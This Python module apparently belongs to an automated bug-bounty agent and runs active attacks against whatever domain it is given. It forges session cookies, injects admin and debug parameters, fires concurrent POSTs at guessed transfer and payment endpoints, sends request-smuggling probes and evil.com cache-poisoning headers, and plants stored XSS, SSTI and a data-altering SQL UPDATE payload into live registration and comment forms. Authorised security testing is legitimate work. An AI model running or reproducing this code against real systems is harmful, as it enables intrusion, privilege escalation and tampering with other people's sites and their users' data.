"""
Bug Bounty Agent - Advanced Attack Techniques
The techniques that separate script kiddies from real hackers.
Session manipulation, business logic, race conditions, smuggling, cache poisoning.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import json
import logging
import re
import time
import urllib.parse
import uuid
from typing import Optional

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)


# ─────────────────────────────────────────
# 1. SESSION MANIPULATION
# ─────────────────────────────────────────

async def test_session_manipulation(domain: str, endpoints: list = None) -> dict:
    """
    Test for session-related vulnerabilities:
    - Session fixation
    - Cookie scope issues
    - Token predictability
    - Expired session handling
    """
    results = {"findings": [], "tested": 0}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:

        # Test 1: Session fixation -- does the app accept externally set session IDs?
        try:
            # Get a session
            resp1 = await client.get(base_url, headers={"User-Agent": USER_AGENTS[0]})
            results["tested"] += 1
            original_cookies = dict(client.cookies)

            # Try setting our own session ID
            fake_session = "AAAA1111BBBB2222CCCC3333DDDD4444"
            for cookie_name in original_cookies:
                # Send request with a forged session cookie
                resp2 = await client.get(
                    base_url,
                    headers={"User-Agent": USER_AGENTS[0], "Cookie": f"{cookie_name}={fake_session}"},
                )
                results["tested"] += 1

                # Check if the fake session was accepted (reflected in Set-Cookie or used)
                set_cookies = resp2.headers.get("set-cookie", "")
                if fake_session in set_cookies or resp2.status_code == 200:
                    # Verify the session wasn't regenerated
                    if fake_session in str(resp2.headers):
                        results["findings"].append({
                            "type": "Session Fixation",
                            "severity": "high",
                            "location": base_url,
                            "evidence": f"Server accepted externally set session ID. Cookie '{cookie_name}' was not regenerated.",
                            "payload": f"Cookie: {cookie_name}={fake_session}",
                            "remediation": "Regenerate session ID on login. Never accept session IDs from URL or user input.",
                        })

        except Exception:
            pass

        # Test 2: Cookie security flags
        try:
            resp = await client.get(base_url, headers={"User-Agent": USER_AGENTS[0]})
            results["tested"] += 1

            for cookie_header in resp.headers.get_list("set-cookie"):
                cookie_name = cookie_header.split("=")[0].strip()
                flags_lower = cookie_header.lower()

                issues = []
                if "secure" not in flags_lower:
                    issues.append("Missing Secure flag (cookie sent over HTTP)")
                if "httponly" not in flags_lower:
                    issues.append("Missing HttpOnly flag (accessible via JavaScript)")
                if "samesite" not in flags_lower:
                    issues.append("Missing SameSite flag (vulnerable to CSRF)")

                # Check cookie scope
                domain_match = re.search(r'domain=([^;]+)', cookie_header, re.I)
                if domain_match:
                    cookie_domain = domain_match.group(1).strip()
                    if cookie_domain.startswith("."):
                        issues.append(f"Broad domain scope: {cookie_domain} (accessible from all subdomains)")

                if issues:
                    results["findings"].append({
                        "type": "Insecure Cookie Configuration",
                        "severity": "medium" if "HttpOnly" in str(issues) else "low",
                        "location": base_url,
                        "evidence": f"Cookie '{cookie_name}': {'; '.join(issues)}",
                        "payload": cookie_header[:100],
                        "remediation": "Set Secure, HttpOnly, and SameSite flags on all session cookies.",
                    })

        except Exception:
            pass

        # Test 3: JWT weaknesses (if JWT tokens are found)
        try:
            resp = await client.get(base_url, headers={"User-Agent": USER_AGENTS[0]})
            results["tested"] += 1
            body = resp.content.decode('utf-8', errors='replace')

            # Find JWTs in response body, headers, or cookies
            jwt_pattern = r'eyJ[A-Za-z0-9-_]+\.eyJ[A-Za-z0-9-_]+\.[A-Za-z0-9-_.+/=]+'
            jwts = re.findall(jwt_pattern, body)
            for cookie_header in resp.headers.get_list("set-cookie"):
                jwts.extend(re.findall(jwt_pattern, cookie_header))

            for jwt in jwts[:3]:
                import base64
                try:
                    # Decode header
                    header_b64 = jwt.split(".")[0]
                    # Add padding
                    header_b64 += "=" * (4 - len(header_b64) % 4)
                    header = json.loads(base64.urlsafe_b64decode(header_b64))

                    alg = header.get("alg", "")

                    if alg == "none" or alg == "None":
                        results["findings"].append({
                            "type": "JWT Algorithm None",
                            "severity": "critical",
                            "location": base_url,
                            "evidence": "JWT uses 'none' algorithm. Tokens can be forged without a key.",
                            "payload": jwt[:50] + "...",
                            "remediation": "Never accept 'none' algorithm. Whitelist allowed algorithms.",
                        })
                    elif alg == "HS256":
                        results["findings"].append({
                            "type": "JWT Weak Algorithm",
                            "severity": "medium",
                            "location": base_url,
                            "evidence": f"JWT uses {alg}. If the secret is weak, tokens can be brute-forced.",
                            "payload": jwt[:50] + "...",
                            "remediation": "Use RS256 or ES256 instead of HS256. Use strong secrets.",
                        })
                except Exception:
                    pass

        except Exception:
            pass

    return results


# ─────────────────────────────────────────
# 2. BUSINESS LOGIC TESTING
# ─────────────────────────────────────────

async def test_business_logic(domain: str, forms: list = None) -> dict:
    """
    Test for business logic flaws:
    - Negative values in amounts/quantities
    - Price manipulation
    - Step skipping (go to step 3 without step 1)
    - Hidden param manipulation (role=admin, is_admin=true)
    """
    results = {"findings": [], "tested": 0}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Logic flaw payloads for different field types
    logic_payloads = {
        # Numeric fields
        "amount": ["-1", "0", "0.001", "999999999", "-999999"],
        "price": ["-1", "0", "0.01", "0.001"],
        "quantity": ["-1", "0", "999999", "-999"],
        "qty": ["-1", "0", "999999"],
        "count": ["-1", "0"],
        "total": ["-1", "0"],
        "discount": ["100", "101", "999", "-1"],
        "coupon": ["ADMIN", "TEST", "DEBUG", "100OFF"],

        # Privilege escalation
        "role": ["admin", "administrator", "root", "superuser"],
        "is_admin": ["true", "1", "yes"],
        "admin": ["true", "1"],
        "access_level": ["admin", "10", "99"],
        "user_type": ["admin", "staff"],
        "permission": ["admin", "all", "*"],
        "group": ["admin", "administrators"],

        # Hidden/debug
        "debug": ["true", "1"],
        "test": ["true", "1"],
        "verbose": ["true", "1"],
        "internal": ["true", "1"],
    }

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        # Get baseline
        try:
            resp = await client.get(base_url, headers={"User-Agent": USER_AGENTS[0]}, follow_redirects=True)
            baseline_len = len(resp.content.decode('utf-8', errors='replace'))
        except Exception:
            return results

        # Test adding hidden params to every page
        test_pages = [base_url]
        if forms:
            test_pages.extend([f.get("action", "") for f in forms if f.get("action")])

        for page_url in test_pages[:5]:
            if not page_url.startswith("http"):
                continue

            for param, values in logic_payloads.items():
                for value in values[:2]:  # Test 2 values per param
                    try:
                        test_url = f"{page_url}{'&' if '?' in page_url else '?'}{param}={value}"
                        resp = await client.get(test_url, headers={"User-Agent": USER_AGENTS[0]}, follow_redirects=True)
                        results["tested"] += 1

                        body = resp.content.decode('utf-8', errors='replace')
                        size_diff = abs(len(body) - baseline_len)

                        # Check for privilege escalation indicators
                        if param in ("role", "is_admin", "admin", "access_level", "user_type", "permission"):
                            # NEW: stricter check — must see specific admin-only content patterns
                            admin_patterns = ["admin dashboard", "manage users", "site administration",
                                              "administrator panel", "user management"]
                            if size_diff > 200 and any(p in body for p in admin_patterns):
                                # additional verification: inject a nonce in the same request and check reflection
                                nonce = uuid.uuid4().hex[:8]
                                test_url2 = f"{test_url}&bbrah_nonce={nonce}"
                                resp2 = await client.get(test_url2, headers={"User-Agent": USER_AGENTS[0]}, follow_redirects=True)
                                if nonce in resp2.text:
                                    results["findings"].append({
                                        "type": "Privilege Escalation via Parameter",
                                        "severity": "critical",
                                        "location": test_url,
                                        "evidence": f"Adding '{param}={value}' reveals admin content ({size_diff} bytes difference)",
                                        "payload": f"{param}={value}",
                                        "remediation": "Never trust client-side role/permission parameters. Enforce authorization server-side.",
                                    })

                        # Check for debug mode
                        if param in ("debug", "test", "verbose", "internal"):
                            if size_diff > 500 or "stack trace" in body.lower() or "debug" in body.lower():
                                results["findings"].append({
                                    "type": "Debug Mode Enabled via Parameter",
                                    "severity": "high",
                                    "location": test_url,
                                    "evidence": f"Adding '{param}={value}' enables debug output ({size_diff} bytes extra)",
                                    "payload": f"{param}={value}",
                                    "remediation": "Remove debug parameters from production. Use environment variables for debug mode.",
                                })

                    except Exception:
                        pass

        # Test forms for numeric manipulation
        if forms:
            for form in forms[:5]:
                action = form.get("action", "")
                fields = form.get("fields", [])
                if not action:
                    continue

                for field in fields:
                    fl = field.lower()
                    for param_name, payloads in logic_payloads.items():
                        if param_name in fl:
                            for value in payloads[:2]:
                                try:
                                    data = {f: "test" for f in fields}
                                    data[field] = value
                                    resp = await client.post(action, data=data, headers={"User-Agent": USER_AGENTS[0]}, follow_redirects=True)
                                    results["tested"] += 1

                                    # Check if negative/zero values are accepted
                                    if value.startswith("-") and resp.status_code == 200:
                                        body = resp.content.decode('utf-8', errors='replace').lower()
                                        if "error" not in body and "invalid" not in body:
                                            results["findings"].append({
                                                "type": "Business Logic Flaw (Negative Value)",
                                                "severity": "high",
                                                "location": f"POST {action} [field: {field}]",
                                                "evidence": f"Negative value '{value}' accepted in '{field}' without validation.",
                                                "payload": f"{field}={value}",
                                                "remediation": f"Validate '{field}' server-side. Reject negative values.",
                                            })
                                            break

                                except Exception:
                                    pass

    return results


# ─────────────────────────────────────────
# 3. RACE CONDITIONS
# ─────────────────────────────────────────

async def test_race_conditions(domain: str, endpoints: list = None) -> dict:
    """
    Test for race conditions by sending concurrent identical requests.
    Catches: double-spend, duplicate actions, time-of-check/time-of-use.
    """
    results = {"findings": [], "tested": 0}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Target state-changing endpoints
    race_targets = []
    if endpoints:
        for ep in endpoints:
            ep_lower = ep.lower()
            if any(action in ep_lower for action in [
                "/transfer", "/pay", "/buy", "/purchase", "/order", "/redeem",
                "/apply", "/coupon", "/vote", "/like", "/follow", "/add",
                "/create", "/delete", "/update", "/submit",
            ]):
                race_targets.append(ep)

    # Also try common paths
    common_race_paths = [
        "/api/transfer", "/api/payment", "/api/order",
        "/api/redeem", "/api/coupon", "/api/apply",
        "/api/vote", "/api/like",
    ]
    for path in common_race_paths:
        race_targets.append(f"{base_url}{path}")

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for target in race_targets[:5]:
            try:
                # Send 10 concurrent identical requests
                async def send_one(i):
                    try:
                        resp = await client.post(
                            target,
                            data={"amount": "1", "action": "test"},
                            headers={"User-Agent": USER_AGENTS[0]},
                        )
                        return {"status": resp.status_code, "size": len(resp.content.decode('utf-8', errors='replace')), "index": i}
                    except Exception:
                        return None

                tasks = [send_one(i) for i in range(10)]
                responses = await asyncio.gather(*tasks)
                results["tested"] += 10

                valid = [r for r in responses if r is not None]
                if not valid:
                    continue

                # Analyze: if multiple 200s on a state-changing endpoint, possible race condition
                success_count = sum(1 for r in valid if r["status"] == 200)
                sizes = set(r["size"] for r in valid if r["status"] == 200)

                if success_count > 1 and len(sizes) > 1:
                    results["findings"].append({
                        "type": "Potential Race Condition",
                        "severity": "medium",
                        "location": target,
                        "evidence": f"{success_count}/10 concurrent requests returned 200 with {len(sizes)} different response sizes. May allow duplicate actions.",
                        "payload": "10 concurrent POST requests",
                        "remediation": "Use database-level locks, mutex, or idempotency keys for state-changing operations.",
                    })

            except Exception:
                pass

    return results


# ─────────────────────────────────────────
# 4. HTTP REQUEST SMUGGLING
# ─────────────────────────────────────────

async def test_request_smuggling(domain: str) -> dict:
    """
    Test for HTTP request smuggling (CL.TE and TE.CL).
    This is advanced -- inconsistencies between frontend and backend parsing.
    """
    results = {"findings": [], "tested": 0}

    base_url = f"https://{domain}"

    async with httpx.AsyncClient(verify=False, timeout=15) as client:
        # Test CL.TE: Content-Length processed by frontend, Transfer-Encoding by backend
        try:
            smuggle_body = "0\r\n\r\nSMUGGLED"
            resp = await client.post(
                base_url,
                content=smuggle_body,
                headers={
                    "User-Agent": USER_AGENTS[0],
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Transfer-Encoding": "chunked",
                    "Content-Length": str(len(smuggle_body)),
                },
            )
            results["tested"] += 1

            # If the server processes both headers differently, it might be vulnerable
            if resp.status_code == 400:
                results["findings"].append({
                    "type": "Potential HTTP Request Smuggling",
                    "severity": "info",
                    "location": base_url,
                    "evidence": "Server returned 400 on CL/TE conflict. May process headers inconsistently. Needs manual verification.",
                    "payload": "CL.TE smuggling probe",
                    "remediation": "Normalize Content-Length and Transfer-Encoding handling. Reject ambiguous requests.",
                })

        except Exception:
            pass

        # Test TE.CL
        try:
            smuggle_body = "1\r\nZ\r\n0\r\n\r\n"
            resp = await client.post(
                base_url,
                content=smuggle_body,
                headers={
                    "User-Agent": USER_AGENTS[0],
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Transfer-Encoding": "chunked",
                },
            )
            results["tested"] += 1

        except Exception:
            pass

        # Test H2 smuggling (HTTP/2)
        try:
            resp = await client.get(
                base_url,
                headers={
                    "User-Agent": USER_AGENTS[0],
                    "Transfer-Encoding": "chunked",
                },
            )
            results["tested"] += 1

            # Check for H2 downgrade
            if "HTTP/2" in str(resp.http_version) if hasattr(resp, 'http_version') else False:
                pass  # Could test H2.CL smuggling

        except Exception:
            pass

    return results


# ─────────────────────────────────────────
# 5. CACHE POISONING
# ─────────────────────────────────────────

async def test_cache_poisoning(domain: str) -> dict:
    """
    Test for web cache poisoning.
    Inject content via unkeyed inputs (headers) that gets cached and served to others.
    """
    results = {"findings": [], "tested": 0}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Unkeyed inputs to test
    poison_headers = [
        {"X-Forwarded-Host": f"evil.com"},
        {"X-Host": f"evil.com"},
        {"X-Forwarded-Scheme": "nothttps"},
        {"X-Original-URL": "/admin"},
        {"X-Forwarded-Prefix": "/evil"},
        {"X-Forwarded-Port": "1337"},
    ]

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        # Get baseline (clean response)
        try:
            clean_resp = await client.get(base_url, headers={"User-Agent": USER_AGENTS[0]})
            results["tested"] += 1
            clean_body = clean_resp.content.decode('utf-8', errors='replace')
            cache_headers = {
                "cache-control": clean_resp.headers.get("cache-control", ""),
                "age": clean_resp.headers.get("age", ""),
                "x-cache": clean_resp.headers.get("x-cache", ""),
                "cf-cache-status": clean_resp.headers.get("cf-cache-status", ""),
                "x-varnish": clean_resp.headers.get("x-varnish", ""),
            }

            # Check if caching is enabled
            is_cached = any(v for v in cache_headers.values())
            if not is_cached and "max-age" not in cache_headers.get("cache-control", ""):
                results["note"] = "No caching detected. Cache poisoning unlikely."
                return results

        except Exception:
            return results

        # Test each poison header
        for headers in poison_headers:
            try:
                poison_headers_full = {"User-Agent": USER_AGENTS[0]}
                poison_headers_full.update(headers)

                resp = await client.get(base_url, headers=poison_headers_full)
                results["tested"] += 1

                body = resp.content.decode('utf-8', errors='replace')
                header_name = list(headers.keys())[0]
                header_value = list(headers.values())[0]

                # Check if the injected value appears in the response
                if header_value in body and header_value not in clean_body:
                    # NEW: Confirm cache by sending a second normal request
                    await asyncio.sleep(0.5)
                    confirm_resp = await client.get(base_url, headers={"User-Agent": USER_AGENTS[0]})
                    if header_value in confirm_resp.text:
                        results["findings"].append({
                            "type": "Web Cache Poisoning",
                            "severity": "high",
                            "location": base_url,
                            "evidence": f"Header '{header_name}: {header_value}' reflected in response. If cached, this poisons the cache for all users.",
                            "payload": f"{header_name}: {header_value}",
                            "remediation": "Don't use unkeyed headers to generate response content. Add Vary header for reflected inputs.",
                        })
                    # else: just a reflected header, not cache poisoning → skip

                # Check if redirect is influenced
                location = resp.headers.get("location", "")
                if header_value in location:
                    results["findings"].append({
                        "type": "Cache Poisoning via Redirect",
                        "severity": "high",
                        "location": base_url,
                        "evidence": f"Header '{header_name}' influences redirect Location header. Cached redirect could send all users to attacker site.",
                        "payload": f"{header_name}: {header_value}",
                        "remediation": "Don't use X-Forwarded-Host or similar headers in redirects. Hardcode the domain.",
                    })

            except Exception:
                pass

    return results


# ─────────────────────────────────────────
# 6. SECOND-ORDER INJECTION
# ─────────────────────────────────────────

async def test_second_order(domain: str, forms: list = None) -> dict:
    """
    Plant payloads that trigger when data is processed later.
    Inject into registration/profile/feedback forms, check if it fires elsewhere.
    """
    results = {"findings": [], "tested": 0, "planted_payloads": []}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Second-order payloads
    second_order_payloads = {
        "xss": '"><img src=x onerror=alert("second_order_xss")>',
        "sqli": "' OR 1=1; UPDATE users SET role='admin' WHERE username='",
        "ssti": "{{7*7}}${7*7}<%=7*7%>",
    }

    # Target: forms that store data (registration, profile, feedback, comments)
    storage_forms = []
    if forms:
        for form in forms:
            action = form.get("action", "").lower()
            if any(word in action for word in [
                "register", "signup", "profile", "feedback", "comment",
                "review", "contact", "support", "create", "post", "submit",
            ]):
                storage_forms.append(form)

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for form in storage_forms[:5]:
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action:
                continue

            for payload_type, payload in second_order_payloads.items():
                data = {}
                for field in fields:
                    fl = field.lower()
                    if fl in ("email", "mail"):
                        data[field] = "test@test.com"
                    elif fl in ("password", "pass", "passwd"):
                        data[field] = "Test123!@#"
                    else:
                        data[field] = payload

                try:
                    resp = await client.post(action, data=data, headers={"User-Agent": USER_AGENTS[0]}, follow_redirects=True)
                    results["tested"] += 1

                    if resp.status_code in (200, 201, 302):
                        results["planted_payloads"].append({
                            "type": payload_type,
                            "form_action": action,
                            "fields_injected": [f for f in fields if f.lower() not in ("email", "password", "pass")],
                            "payload": payload[:60],
                        })

                except Exception:
                    pass

    if results["planted_payloads"]:
        results["findings"].append({
            "type": "Second-Order Injection (Planted)",
            "severity": "info",
            "location": "Multiple forms",
            "evidence": f"Planted {len(results['planted_payloads'])} second-order payloads in {len(storage_forms)} forms. Check admin panels and data views for trigger.",
            "payload": "XSS + SQLi + SSTI payloads stored in form fields",
            "remediation": "Sanitize data on OUTPUT as well as input. Use parameterized queries everywhere data is read.",
        })

    return results


# ─────────────────────────────────────────
# MASTER FUNCTION
# ─────────────────────────────────────────

async def run_advanced_attacks(domain: str, knowledge_data: dict = None) -> dict:
    """Run all advanced attack techniques."""
    endpoints = knowledge_data.get("endpoints", []) if knowledge_data else []
    forms = knowledge_data.get("forms", []) if knowledge_data else []

    results = {
        "domain": domain,
        "findings": [],
        "total_tested": 0,
    }

    # Run all tests
    tests = [
        ("Session Manipulation", test_session_manipulation(domain, endpoints)),
        ("Business Logic", test_business_logic(domain, forms)),
        ("Race Conditions", test_race_conditions(domain, endpoints)),
        ("Request Smuggling", test_request_smuggling(domain)),
        ("Cache Poisoning", test_cache_poisoning(domain)),
        ("Second-Order Injection", test_second_order(domain, forms)),
    ]

    for name, coro in tests:
        try:
            result = await coro
            results["findings"].extend(result.get("findings", []))
            results["total_tested"] += result.get("tested", 0)
        except Exception as e:
            logger.error(f"Advanced attack '{name}' failed: {e}")

    results["total_findings"] = len(results["findings"])
    return results
